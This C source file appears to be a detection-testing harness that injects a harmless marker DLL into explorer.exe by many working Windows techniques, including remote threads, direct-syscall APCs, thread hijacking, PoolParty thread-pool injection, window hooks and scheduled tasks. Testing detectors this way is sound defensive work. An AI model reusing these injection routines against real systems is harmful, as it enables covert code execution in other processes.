/* winj.c -> winj-<technique>.exe : one way of running code in a process the sample did not start, per run.
 * The technique is the part of the program's own name after "winj-". The payload is always the same harmless
 * library (mark.dll), which leaves an empty file named after the process it was loaded into.
 *
 *   crt       OpenProcess, VirtualAllocEx, WriteProcessMemory, CreateRemoteThread(LoadLibraryW)   (al-khaser's first)
 *   apcnext   thread handles from NtGetNextThread, NtQueueApcThread, both by direct syscall
 *   apc2      the same with NtQueueApcThreadEx2 and a special user APC, on one thread
 *   ctx       SuspendThread, GetThreadContext, SetThreadContext, ResumeThread on the shell's window thread
 *   tpdirect  PoolParty's variant 7: a TP_DIRECT posted to the target's own I/O completion port. No thread of the
 *             target is created, queued to or changed
 *   hook      SetWindowsHookEx(WH_GETMESSAGE) with the library, on the shell's window thread
 *   task      a copy of this program written to disk and started by the Task Scheduler from an XML task
 *   wx        nothing is made to run: memory of the shell's written while it may not run, made executable, written
 *             again. What the engine says of the page at each write (TargetExecutable) is in the trace
 *   straddle  nothing is made to run: one write that begins in a page of the shell's that may not run and ends in
 *             the next, which may. The engine says of the write that it lands in memory that may run
 *   khandle   nothing is written: NtWriteVirtualMemory by direct syscall with the shell's handle and bit 31 set,
 *             a handle only the kernel's own callers have. Refused, and the engine names nobody
 *   past      nothing is written: the same call with a handle far past the end of this process's handle table.
 *             Refused, and the engine names nobody
 *   stale     no thread is made: NtCreateThreadEx through the shell's handle after it was closed by a call that is
 *             not NtClose (DuplicateHandle with no target, closing its source). Refused, and the engine names nobody
 *   zero      nothing is written: NtWriteVirtualMemory of no bytes at an address in code of the shell's. The kernel
 *             says success, and the engine does not say that bytes landed in memory that may run
 *   alk       al-khaser's own binary with --check CODE_INJECTIONS, beside a notepad.exe the Task Scheduler started.
 *             Only in a build with -DALK (build_windows.sh, ALKHASER in site.conf)
 *   none      the control: starts, waits as long and leaves, with no call into another process
 *
 * Markers are empty files in C:\Users\Public\nv: filetracer puts their names in the trace.
 */
#include <windows.h>
#include <tlhelp32.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* -DALK="<path of al-khaser_x64.exe>" builds the alk technique in, with that binary inside */

__asm__(".section .rdata,\"dr\"\n"
        ".globl dll_start\n.globl dll_end\n"
        "dll_start:\n.incbin \"obj/mark.dll\"\ndll_end:\n"
        ".text\n"
        /* sc(number, a1, a2, ...): a system service called from here, not through ntdll */
        ".globl sc\nsc:\n"
        "  mov %ecx, %eax\n  mov %rdx, %r10\n  mov %r8, %rdx\n  mov %r9, %r8\n  mov 0x28(%rsp), %r9\n"
        "  add $8, %rsp\n  syscall\n  sub $8, %rsp\n  ret\n"
        /* What a hijacked thread runs: LoadLibraryW(path) with everything it had put back, then on where it was */
        ".globl ctx_stub\n.globl ctx_stub_end\nctx_stub:\n"
        "  pushfq\n  push %rax\n  push %rcx\n  push %rdx\n  push %r8\n  push %r9\n  push %r10\n  push %r11\n  push %rbp\n"
        "  mov %rsp, %rbp\n  and $-16, %rsp\n  sub $0x20, %rsp\n"
        "  movabs $0x1111111111111111, %rcx\n  movabs $0x2222222222222222, %rax\n  call *%rax\n"
        "  mov %rbp, %rsp\n  pop %rbp\n  pop %r11\n  pop %r10\n  pop %r9\n  pop %r8\n  pop %rdx\n  pop %rcx\n  pop %rax\n  popfq\n"
        "  jmp *0f(%rip)\n0:\n  .quad 0x3333333333333333\n"
        "ctx_stub_end:\n");
#ifdef ALK
__asm__(".section .rdata,\"dr\"\n.globl alk_start\n.globl alk_end\nalk_start:\n.incbin \"" ALK "\"\nalk_end:\n.text\n");
#endif

extern const unsigned char dll_start[], dll_end[], alk_start[], alk_end[], ctx_stub[], ctx_stub_end[];
extern LONG sc(DWORD number, ...);

static wchar_t DIR[MAX_PATH];       /* %LOCALAPPDATA%\nv: where this program writes its files */

static void mark(const char *fmt, ...)
{
    char name[200], path[280];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(name, sizeof name, fmt, ap);
    va_end(ap);
    for (char *c = name; *c; c++)
        if (!(*c >= '0' && *c <= '9') && !(*c >= 'a' && *c <= 'z') && !(*c >= 'A' && *c <= 'Z') && *c != '-' && *c != '.')
            *c = '_';
    CreateDirectoryA("C:\\Users\\Public\\nv", NULL);
    snprintf(path, sizeof path, "C:\\Users\\Public\\nv\\%s", name);
    HANDLE h = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE)
        CloseHandle(h);
}

static DWORD pid_of(const wchar_t *name)
{
    PROCESSENTRY32W e;
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    DWORD pid = 0;
    if (s == INVALID_HANDLE_VALUE)
        return 0;
    e.dwSize = sizeof e;
    for (BOOL ok = Process32FirstW(s, &e); ok; ok = Process32NextW(s, &e))
        if (!lstrcmpiW(e.szExeFile, name) && e.th32ProcessID != GetCurrentProcessId()) {
            pid = e.th32ProcessID;
            break;
        }
    CloseHandle(s);
    return pid;
}

/* A file of ours in DIR, written from memory this program has touched */
static BOOL drop(const wchar_t *name, const unsigned char *from, const unsigned char *to, wchar_t *out)
{
    DWORD len = (DWORD)(to - from), wrote = 0;
    unsigned char *copy = malloc(len);
    _snwprintf(out, MAX_PATH, L"%s\\%s", DIR, name);
    HANDLE h = CreateFileW(out, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE || !copy)
        return FALSE;
    memcpy(copy, from, len);
    WriteFile(h, copy, len, &wrote, NULL);
    CloseHandle(h);
    free(copy);
    return wrote == len;
}

static void *remote_put(HANDLE p, const void *data, SIZE_T len, DWORD protect)
{
    SIZE_T done = 0;
    void *at = VirtualAllocEx(p, NULL, len < 4096 ? 4096 : len, MEM_COMMIT | MEM_RESERVE, protect);
    if (at && !WriteProcessMemory(p, at, data, len, &done))
        return NULL;
    return at;
}

static void *remote_path(HANDLE p, const wchar_t *dll)
{
    return remote_put(p, dll, (lstrlenW(dll) + 1) * sizeof(wchar_t), PAGE_READWRITE);
}

static int run(wchar_t *command, const wchar_t *cwd, DWORD wait_ms, HANDLE output)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    DWORD code = 0xffff;
    memset(&si, 0, sizeof si);
    si.cb = sizeof si;
    if (output) {
        si.dwFlags = STARTF_USESTDHANDLES;
        si.hStdOutput = si.hStdError = output;
    }
    if (!CreateProcessW(NULL, command, NULL, NULL, output != NULL, CREATE_NO_WINDOW, NULL, cwd, &si, &pi))
        return -(int)GetLastError();
    if (WaitForSingleObject(pi.hProcess, wait_ms) == WAIT_OBJECT_0)
        GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return (int)code;
}

/* ---- the techniques ---------------------------------------------------------------------------------------- */

static int by_remote_thread(HANDLE p, const wchar_t *dll)
{
    void *path = remote_path(p, dll);
    HANDLE t = path ? CreateRemoteThread(p, NULL, 0, (LPTHREAD_START_ROUTINE)LoadLibraryW, path, 0, NULL) : NULL;
    if (!t)
        return (int)GetLastError();
    WaitForSingleObject(t, 10000);
    CloseHandle(t);
    return 0;
}

/* The number of a system service, from its stub in ntdll (mov r10, rcx; mov eax, N) */
static DWORD number_of(const char *name)
{
    const BYTE *p = (const BYTE *)GetProcAddress(GetModuleHandleA("ntdll.dll"), name);
    return p && p[0] == 0x4c && p[1] == 0x8b && p[2] == 0xd1 && p[3] == 0xb8 ? *(const DWORD *)(p + 4) : 0xffffffff;
}

static int by_apc(HANDLE p, const wchar_t *dll, BOOL special)
{
    DWORD next = number_of("NtGetNextThread"), queue = number_of(special ? "NtQueueApcThreadEx2" : "NtQueueApcThread");
    void *path = remote_path(p, dll);
    HANDLE thread = NULL, got = NULL;
    int queued = 0, seen = 0;
    LONG status = -1;
    if (next == 0xffffffff || queue == 0xffffffff || !path)
        return -1;
    /* No thread of the target is ever opened by its number: each handle is the kernel's next one */
    while (seen < 64 && queued < (special ? 1 : 64)
           && sc(next, p, thread, (ULONG_PTR)THREAD_ALL_ACCESS, (ULONG_PTR)0, (ULONG_PTR)0, &got) >= 0) {
        seen++;
        thread = got;
        status = special ? sc(queue, thread, (ULONG_PTR)0, (ULONG_PTR)1 /* special user APC */, LoadLibraryW, path,
                              (ULONG_PTR)0, (ULONG_PTR)0)
                         : sc(queue, thread, LoadLibraryW, path, (ULONG_PTR)0, (ULONG_PTR)0);
        if (status >= 0)
            queued++;
    }
    mark("apc-seen-%d-queued-%d-status-%lx-numbers-%lx-%lx", seen, queued, (unsigned long)status, next, queue);
    return queued ? 0 : 1;
}

static BOOL patch(unsigned char *code, SIZE_T len, ULONG64 magic, ULONG64 value)
{
    for (SIZE_T i = 0; i + 8 <= len; i++)
        if (!memcmp(code + i, &magic, 8)) {
            memcpy(code + i, &value, 8);
            return TRUE;
        }
    return FALSE;
}

static int by_context(HANDLE p, DWORD tid, const wchar_t *dll)
{
    unsigned char code[256];
    SIZE_T len = (SIZE_T)(ctx_stub_end - ctx_stub);
    CONTEXT c;
    void *path = remote_path(p, dll), *stub;
    HANDLE t = OpenThread(THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT, FALSE, tid);
    BOOL set;
    if (!t || !path || len > sizeof code)
        return -1;
    if (SuspendThread(t) == (DWORD)-1)
        return -2;
    memset(&c, 0, sizeof c);
    c.ContextFlags = CONTEXT_CONTROL;
    if (!GetThreadContext(t, &c)) {
        ResumeThread(t);
        return -3;
    }
    memcpy(code, ctx_stub, len);
    if (!patch(code, len, 0x1111111111111111ULL, (ULONG64)(ULONG_PTR)path)
            || !patch(code, len, 0x2222222222222222ULL, (ULONG64)(ULONG_PTR)LoadLibraryW)
            || !patch(code, len, 0x3333333333333333ULL, c.Rip)
            || !(stub = remote_put(p, code, len, PAGE_EXECUTE_READWRITE))) {
        ResumeThread(t);
        return -4;
    }
    c.Rip = (ULONG64)(ULONG_PTR)stub;
    set = SetThreadContext(t, &c);
    ResumeThread(t);
    for (int i = 0; i < 6; i++) {       /* the thread waits for a message: give it one */
        PostThreadMessageW(tid, WM_NULL, 0, 0);
        Sleep(300);
    }
    CloseHandle(t);
    return set ? 0 : -5;
}

typedef struct { HANDLE HandleValue; ULONG_PTR HandleCount, PointerCount; ULONG GrantedAccess, ObjectTypeIndex, HandleAttributes, Reserved; } HANDLE_ENTRY;
typedef struct { ULONG_PTR NumberOfHandles, Reserved; HANDLE_ENTRY Handles[1]; } HANDLE_SNAPSHOT;
typedef struct { USHORT Length, MaximumLength; PWSTR Buffer; } USTRING;
/* TP_DIRECT of Windows 10 and 11, x64: 72 bytes, the callback at 56 */
typedef struct { void *Callbacks; UINT32 NumaNode; UINT8 IdealProcessor; char Pad[3]; LIST_ENTRY ListEntry; UINT64 Lock;
                 LIST_ENTRY IoCompletionInformationList; void *Callback; UINT32 NumaNode2; UINT8 IdealProcessor2; char Pad2[3]; } TP_DIRECT_;

/* A handle of ours on the I/O completion port of the target's thread pool: the first of that type among its handles */
static HANDLE io_port_of(HANDLE p, int *looked)
{
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    LONG (NTAPI *query)(HANDLE, ULONG, PVOID, ULONG, PULONG) = (void *)GetProcAddress(ntdll, "NtQueryInformationProcess");
    LONG (NTAPI *object)(HANDLE, ULONG, PVOID, ULONG, PULONG) = (void *)GetProcAddress(ntdll, "NtQueryObject");
    ULONG len = 1 << 20, need = 0;
    HANDLE_SNAPSHOT *snap = malloc(len);
    LONG status;
    while (snap && (status = query(p, 51 /* ProcessHandleInformation */, snap, len, &need)) == (LONG)0xC0000004) {
        len = need + 65536;
        snap = realloc(snap, len);
    }
    if (!snap || status < 0)
        return NULL;
    for (ULONG_PTR i = 0; i < snap->NumberOfHandles; i++) {
        HANDLE dup = NULL;
        BYTE info[1024];
        if (!DuplicateHandle(p, snap->Handles[i].HandleValue, GetCurrentProcess(), &dup, 0x1F0003 /* IO_COMPLETION_ALL_ACCESS */,
                             FALSE, 0))
            continue;
        (*looked)++;
        if (object(dup, 2 /* ObjectTypeInformation */, info, sizeof info, NULL) >= 0) {
            USTRING *type = (USTRING *)info;
            if (type->Length == 24 && !memcmp(type->Buffer, L"IoCompletion", 24))
                return dup;
        }
        CloseHandle(dup);
    }
    return NULL;
}

static int by_thread_pool(HANDLE p, const wchar_t *dll)
{
    LONG (NTAPI *post)(HANDLE, PVOID, PVOID, LONG, ULONG_PTR) = (void *)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtSetIoCompletion");
    unsigned char stub[22] = { 0x48, 0xB9, 0, 0, 0, 0, 0, 0, 0, 0,      /* mov rcx, path */
                               0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0,      /* mov rax, LoadLibraryW */
                               0xFF, 0xE0 };                            /* jmp rax */
    TP_DIRECT_ direct;
    void *path = remote_path(p, dll), *code, *where;
    ULONG64 load = (ULONG64)(ULONG_PTR)LoadLibraryW, at = (ULONG64)(ULONG_PTR)path;
    int looked = 0;
    HANDLE port;
    LONG status;
    if (!path || !post)
        return -1;
    memcpy(stub + 2, &at, 8);
    memcpy(stub + 12, &load, 8);
    if (!(code = remote_put(p, stub, sizeof stub, PAGE_EXECUTE_READWRITE)))
        return -2;
    memset(&direct, 0, sizeof direct);
    direct.Callback = code;
    if (!(where = remote_put(p, &direct, sizeof direct, PAGE_READWRITE)))
        return -3;
    port = io_port_of(p, &looked);
    mark("tp-handles-looked-at-%d-port-%d", looked, port != NULL);
    if (!port)
        return -4;
    /* The packet a worker of the target's pool takes off its own port: it calls direct.Callback */
    status = post(port, where, NULL, 0, 0);
    mark("tp-posted-status-%lx", (unsigned long)status);
    return status >= 0 ? 0 : -5;
}

/* Nothing is made to run. Memory of the target written while it may not run -- twice, because the page is not
 * there the first time -- then made executable and written again: what the engine reads of the page at each write
 * is in the trace. */
static int by_write_then_executable(HANDLE p)
{
    unsigned char bytes[64];
    SIZE_T done = 0;
    DWORD old = 0;
    int ok = 0;
    void *at = VirtualAllocEx(p, NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!at)
        return -1;
    memset(bytes, 0xC3, sizeof bytes);
    ok += WriteProcessMemory(p, at, bytes, sizeof bytes, &done) != 0;
    ok += WriteProcessMemory(p, at, bytes, sizeof bytes, &done) != 0;
    ok += VirtualProtectEx(p, at, 4096, PAGE_EXECUTE_READWRITE, &old) != 0;
    ok += WriteProcessMemory(p, at, bytes, sizeof bytes, &done) != 0;
    mark("wx-ok-%d-of-4", ok);
    return ok == 4 ? 0 : 1;
}

/* Nothing is made to run. Two pages of the target, the first for data and the second for code, each written once
 * so that it is there; then one write that begins in the last bytes of the first and ends in the second. What the
 * engine says of that write (TargetExecutable) is in the trace: some of it lands in memory that may run. */
static int by_straddling_write(HANDLE p)
{
    unsigned char bytes[64];
    SIZE_T done = 0;
    DWORD old = 0;
    int ok = 0;
    unsigned char *at = VirtualAllocEx(p, NULL, 8192, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!at)
        return -1;
    memset(bytes, 0xC3, sizeof bytes);
    ok += VirtualProtectEx(p, at + 4096, 4096, PAGE_EXECUTE_READWRITE, &old) != 0;
    ok += WriteProcessMemory(p, at, bytes, 8, &done) != 0;
    ok += WriteProcessMemory(p, at + 4096 + 64, bytes, 8, &done) != 0;
    ok += WriteProcessMemory(p, at + 4096 - 8, bytes, 32, &done) != 0;
    mark("straddle-ok-%d-of-4-last-wrote-%lu", ok, (unsigned long)done);
    return ok == 4 ? 0 : 1;
}

/* Nothing is written. NtWriteVirtualMemory with a handle no caller in user mode can have: the shell's with bit 31
 * set, which is how the kernel's own callers name a handle of the System process's table. The kernel refuses it
 * (its status is in the marker), and the engine's record of the call must name nobody. */
static int by_kernel_handle(HANDLE p)
{
    unsigned char bytes[8] = { 0xC3 };
    SIZE_T done = 0;
    void *at = VirtualAllocEx(p, NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    HANDLE high = (HANDLE)((ULONG_PTR)p | 0x80000000);
    LONG status = sc(number_of("NtWriteVirtualMemory"), high, at, bytes, sizeof bytes, &done);
    mark("khandle-handle-%lx-status-%08lx-wrote-%lu", (unsigned long)(ULONG_PTR)high, (unsigned long)status, (unsigned long)done);
    return status ? 0 : 1;          /* 0: refused, as it has to be */
}

/* Nothing is written. A handle this process's table has no entry for, far past its end: what is read as an entry
 * there is whatever memory follows the table. Refused, and the engine's record of the call must name nobody. */
static int by_handle_past_the_table(HANDLE p)
{
    unsigned char bytes[8] = { 0xC3 };
    SIZE_T done = 0;
    void *at = VirtualAllocEx(p, NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    HANDLE past = (HANDLE)(ULONG_PTR)0x7ffffff0;
    LONG status = sc(number_of("NtWriteVirtualMemory"), past, at, bytes, sizeof bytes, &done);
    mark("past-handle-%lx-status-%08lx-wrote-%lu", (unsigned long)(ULONG_PTR)past, (unsigned long)status, (unsigned long)done);
    return status ? 0 : 1;          /* 0: refused, as it has to be */
}

/* No thread is made. The shell's handle is closed by DuplicateHandle with no target, which closes its source and
 * is no NtClose, and NtCreateThreadEx is then called through the number it had: refused, and the engine's record
 * must name nobody, whatever was once seen opened under that number. A copy made first keeps the number from being
 * given out again at once (with the copy made by the same call, it came back under the source's own number, and
 * the thread was made). Were the call not refused, the thread would return from GetTickCount and end. */
static int by_closed_handle(HANDLE p)
{
    HANDLE copy = NULL, thread = NULL;
    BOOL copied = DuplicateHandle(GetCurrentProcess(), p, GetCurrentProcess(), &copy, 0, FALSE, DUPLICATE_SAME_ACCESS);
    BOOL moved = copied && DuplicateHandle(GetCurrentProcess(), p, NULL, NULL, 0, FALSE, DUPLICATE_CLOSE_SOURCE);
    LONG status = !moved ? -1 : sc(number_of("NtCreateThreadEx"), &thread, (SIZE_T)THREAD_ALL_ACCESS, NULL, p,
                                   GetProcAddress(GetModuleHandleA("kernel32.dll"), "GetTickCount"), NULL,
                                   (SIZE_T)0, (SIZE_T)0, (SIZE_T)0, (SIZE_T)0, NULL);
    mark("stale-moved-%d-handle-%lx-copy-%lx-status-%08lx-thread-%lx", (int)moved, (unsigned long)(ULONG_PTR)p,
         (unsigned long)(ULONG_PTR)copy, (unsigned long)status, (unsigned long)(ULONG_PTR)thread);
    return moved && status ? 0 : 1; /* 0: refused, as it has to be */
}

/* Nothing is written. No bytes, at an address in code of the shell's: ntdll.dll is at the same address in every
 * process. The kernel says success, having written nothing. */
static int by_write_of_nothing(HANDLE p)
{
    unsigned char byte = 0xC3;
    SIZE_T done = 99;
    void *at = (unsigned char *)GetModuleHandleA("ntdll.dll") + 0x1000;
    LONG status = sc(number_of("NtWriteVirtualMemory"), p, at, &byte, (SIZE_T)0, &done);
    mark("zero-status-%08lx-wrote-%lu", (unsigned long)status, (unsigned long)done);
    return status ? 1 : 0;
}

static int by_hook(DWORD tid, const wchar_t *dll)
{
    HMODULE module = LoadLibraryW(dll);
    HOOKPROC proc = module ? (HOOKPROC)GetProcAddress(module, "HookProc") : NULL;
    HHOOK hook = proc ? SetWindowsHookExW(WH_GETMESSAGE, proc, module, tid) : NULL;
    if (!hook)
        return (int)GetLastError() ? (int)GetLastError() : -1;
    for (int i = 0; i < 10; i++) {
        PostThreadMessageW(tid, WM_NULL, 0, 0);
        Sleep(500);
    }
    return 0;       /* left set until this program ends */
}

/* A task for the Task Scheduler from an XML file, run at once: no command of it is on any command line */
static int task(const wchar_t *name, const wchar_t *command)
{
    static wchar_t xml[4096];
    wchar_t path[MAX_PATH], line[1024];
    DWORD wrote = 0;
    int made, ran;
    int n = _snwprintf(xml, 4096,
        L"\xFEFF<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n"
        L"<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n"
        L"  <Principals><Principal id=\"Author\"><LogonType>InteractiveToken</LogonType><RunLevel>LeastPrivilege</RunLevel></Principal></Principals>\r\n"
        L"  <Settings><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy><DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>"
        L"<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries><AllowStartOnDemand>true</AllowStartOnDemand><Enabled>true</Enabled></Settings>\r\n"
        L"  <Actions Context=\"Author\"><Exec><Command>%s</Command></Exec></Actions>\r\n"
        L"</Task>\r\n", command);
    _snwprintf(path, MAX_PATH, L"%s\\%s.xml", DIR, name);
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE || n <= 0)
        return -1;
    WriteFile(h, xml, (DWORD)n * sizeof(wchar_t), &wrote, NULL);
    CloseHandle(h);
    _snwprintf(line, 1024, L"schtasks.exe /Create /TN %s /XML \"%s\" /F", name, path);
    made = run(line, NULL, 30000, NULL);
    _snwprintf(line, 1024, L"schtasks.exe /Run /TN %s", name);
    ran = run(line, NULL, 30000, NULL);
    mark("task-%ls-create-%d-run-%d", name, made, ran);
    return made ? made : ran;
}

static int by_task(void)
{
    wchar_t self[MAX_PATH], copy[MAX_PATH];
    HANDLE in;
    DWORD size, got = 0;
    unsigned char *body;
    BOOL ok;
    GetModuleFileNameW(NULL, self, MAX_PATH);
    in = CreateFileW(self, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (in == INVALID_HANDLE_VALUE)
        return -1;
    size = GetFileSize(in, NULL);
    body = malloc(size);
    ok = body && ReadFile(in, body, size, &got, NULL) && got == size;
    CloseHandle(in);
    if (!ok || !drop(L"upd-task.exe", body, body + size, copy))
        return -2;
    return task(L"nvtask", copy);
}

#ifdef ALK
/* al-khaser as it is distributed, with its own injections switched on. They look for notepad.exe and for
 * InjectedDLL.dll in the current directory. */
static int by_al_khaser(void)
{
    wchar_t dll[MAX_PATH], exe[MAX_PATH], out[MAX_PATH], line[MAX_PATH + 64];
    SECURITY_ATTRIBUTES inherit = { sizeof inherit, NULL, TRUE };
    DWORD notepad = 0, size = 0, got = 0;
    HANDLE log;
    int rc, lines = 0;
    if (!drop(L"InjectedDLL.dll", dll_start, dll_end, dll) || !drop(L"al-khaser_x64.exe", alk_start, alk_end, exe))
        return -1;
    /* A notepad nobody of this program's started: the Task Scheduler does, from a task that names a file of Windows' */
    task(L"nvnote", L"C:\\Windows\\System32\\notepad.exe");
    for (int i = 0; i < 60 && !(notepad = pid_of(L"notepad.exe")); i++)
        Sleep(500);
    mark("alk-notepad-pid-%lu", notepad);
    Sleep(3000);
    _snwprintf(out, MAX_PATH, L"%s\\alk.txt", DIR);
    log = CreateFileW(out, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, &inherit, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    _snwprintf(line, MAX_PATH + 64, L"\"%s\" --check CODE_INJECTIONS", exe);
    rc = run(line, DIR, 70000, log == INVALID_HANDLE_VALUE ? NULL : log);
    /* What it printed, as marker names: the lines that say what an injection did */
    if (log != INVALID_HANDLE_VALUE) {
        static char text[65536];
        size = GetFileSize(log, NULL);
        SetFilePointer(log, 0, NULL, FILE_BEGIN);
        ReadFile(log, text, size < sizeof text - 1 ? size : sizeof text - 1, &got, NULL);
        CloseHandle(log);
        text[got] = 0;
        for (char *l = strtok(text, "\r\n"); l && lines < 40; l = strtok(NULL, "\r\n"))
            if (strstr(l, "[") && strlen(l) > 6)
                mark("alk-%02d-%.90s", lines++, l);
    }
    mark("alk-exit-%d-output-%lu", rc, size);
    return rc;
}

#endif

int main(void)
{
    wchar_t self[MAX_PATH], dll[MAX_PATH], name[64];
    const wchar_t *base = self, *dot;
    char tech[32] = "";
    DWORD pid = 0, tid;
    HANDLE p;
    int rc = -100;

    GetModuleFileNameW(NULL, self, MAX_PATH);
    for (const wchar_t *c = self; *c; c++)
        if (*c == L'\\')
            base = c + 1;
    if (!_wcsnicmp(base, L"winj-", 5) && (dot = wcschr(base, L'.')) && dot - base - 5 < (int)sizeof tech)
        for (int i = 0; base + 5 + i < dot; i++)
            tech[i] = (char)base[5 + i];
    if (!tech[0]) {                 /* the copy a broker started: say so, and no more */
        mark("ran-as-%ls-pid-%lu", base, GetCurrentProcessId());
        Sleep(5000);
        return 0;
    }
    ExpandEnvironmentStringsW(L"%LOCALAPPDATA%\\nv", DIR, MAX_PATH);
    CreateDirectoryW(DIR, NULL);
    mark("begin-%s-pid-%lu", tech, GetCurrentProcessId());
    Sleep(10000);                   /* the hooks are armed */

    if (!strcmp(tech, "none")) {
        rc = 0;                     /* the control: starts, waits and leaves, touching nothing */
    } else if (!strcmp(tech, "task")) {
        rc = by_task();
#ifdef ALK
    } else if (!strcmp(tech, "alk")) {
        rc = by_al_khaser();
#endif
    } else {
        /* The shell: the process of the desktop's window, and the thread that reads its messages */
        tid = GetWindowThreadProcessId(GetShellWindow(), &pid);
        if (!pid)
            pid = pid_of(L"explorer.exe");
        _snwprintf(name, 64, L"mark-%S.dll", tech);
        p = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        mark("target-pid-%lu-tid-%lu-opened-%d-dropped-%d", pid, tid, p != NULL, drop(name, dll_start, dll_end, dll));
        if (!p)
            rc = -(int)GetLastError();
        else if (!strcmp(tech, "crt"))
            rc = by_remote_thread(p, dll);
        else if (!strcmp(tech, "apcnext"))
            rc = by_apc(p, dll, FALSE);
        else if (!strcmp(tech, "apc2"))
            rc = by_apc(p, dll, TRUE);
        else if (!strcmp(tech, "ctx"))
            rc = by_context(p, tid, dll);
        else if (!strcmp(tech, "tpdirect"))
            rc = by_thread_pool(p, dll);
        else if (!strcmp(tech, "hook"))
            rc = by_hook(tid, dll);
        else if (!strcmp(tech, "wx"))
            rc = by_write_then_executable(p);
        else if (!strcmp(tech, "straddle"))
            rc = by_straddling_write(p);
        else if (!strcmp(tech, "khandle"))
            rc = by_kernel_handle(p);
        else if (!strcmp(tech, "past"))
            rc = by_handle_past_the_table(p);
        else if (!strcmp(tech, "stale"))
            rc = by_closed_handle(p);
        else if (!strcmp(tech, "zero"))
            rc = by_write_of_nothing(p);
        else
            mark("unknown-technique");
    }
    mark("after-%s-rc-%d", tech, rc);
    Sleep(25000);                   /* what the target does now is in the trace */
    mark("end");
    return 0;
}
